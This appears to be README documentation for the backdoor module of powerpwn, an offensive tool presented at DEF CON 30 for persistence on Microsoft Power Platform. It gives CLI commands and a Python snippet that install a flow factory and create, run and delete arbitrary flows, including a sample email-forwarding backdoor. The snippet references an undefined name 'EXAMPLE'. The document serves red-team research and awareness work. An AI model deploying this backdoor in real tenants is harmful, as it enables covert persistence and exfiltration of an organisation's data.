# Description

Maintain persistency on Power Platform by installing an automation factory that creates, executes and deletes arbitrary commands.

This capability was first presented at a DEFCON30 talk titled [Low Code High Risk - Enterprise Domination via Low Code Abuse](https://forum.defcon.org/node/242003):

[![DEF CON 30 - Michael Bargury - Low Code High Risk - Enterprise Domination via Low Code Abuse](https://img.youtube.com/vi/D3A62Rzozq4/0.jpg)](https://www.youtube.com/watch?v=D3A62Rzozq4&t=1474s)

Inspired by a 2020 APT-related incident reported by Microsoft DART:
> Threat actors create rules in the company's IT environment to automate data exfiltration to a third-party cloud storage solution.

For more info about the incident:
* [Microsoft DART report](https://github.com/mbrg/power-pwn/blob/main/wiki/then-there-were-six.pdf) 
* [Analysis focused on Power Automate](https://www.zenity.io/hackers-abuse-low-code-platforms-and-turn-them-against-their-owners/)

# Usage

## powerpwn cli
* Install the backdoor flow factory by running:
  
  `powerpwn backdoor -e {environment-id} install-factory -c {flow management connector connection id} -t {tenant}`
* Run `powerpwn --help` to get all available commands.
* To create flow run `powerpwn backdoor -e {environment-id} create-flow -webhook-url {url to installed factory} -i {full path to input}`
	* You can find an example to input file in samples/sample_backdoor_flow_cli_input.json
* To delete flow run `powerpwn -e {environment-id} backdoor delete-flow -webhook-url {url to installed factory} -f {flow-id}`
* To get all connections run `powerpwn backdoor -e {environment-id} get-connections -webhook-url {url to installed factory} -o {output file}`

## Python library

```python
from powerpwn.powerdoor.backdoor_flow import BackdoorFlow
from powerpwn.powerdoor.samples.forward_email_backdoor_flow import SAMPLE_FLOW
POST_URL = ""
factory = BackdoorFlow(post_url=POST_URL)

flow = factory.create_flow(
    environment_id=SAMPLE_FLOW["environment"], 
    flow_display_name=SAMPLE_FLOW["flowDisplayName"], 
    flow_definition=SAMPLE_FLOW["flowDefinition"], 
    flow_state=SAMPLE_FLOW["flowState"], 
    connection_references=EXAMPLE["connectionReferences"]
)

factory.delete_flow(environment_id=SAMPLE_FLOW["environment"], flow_id=flow["name"])
```
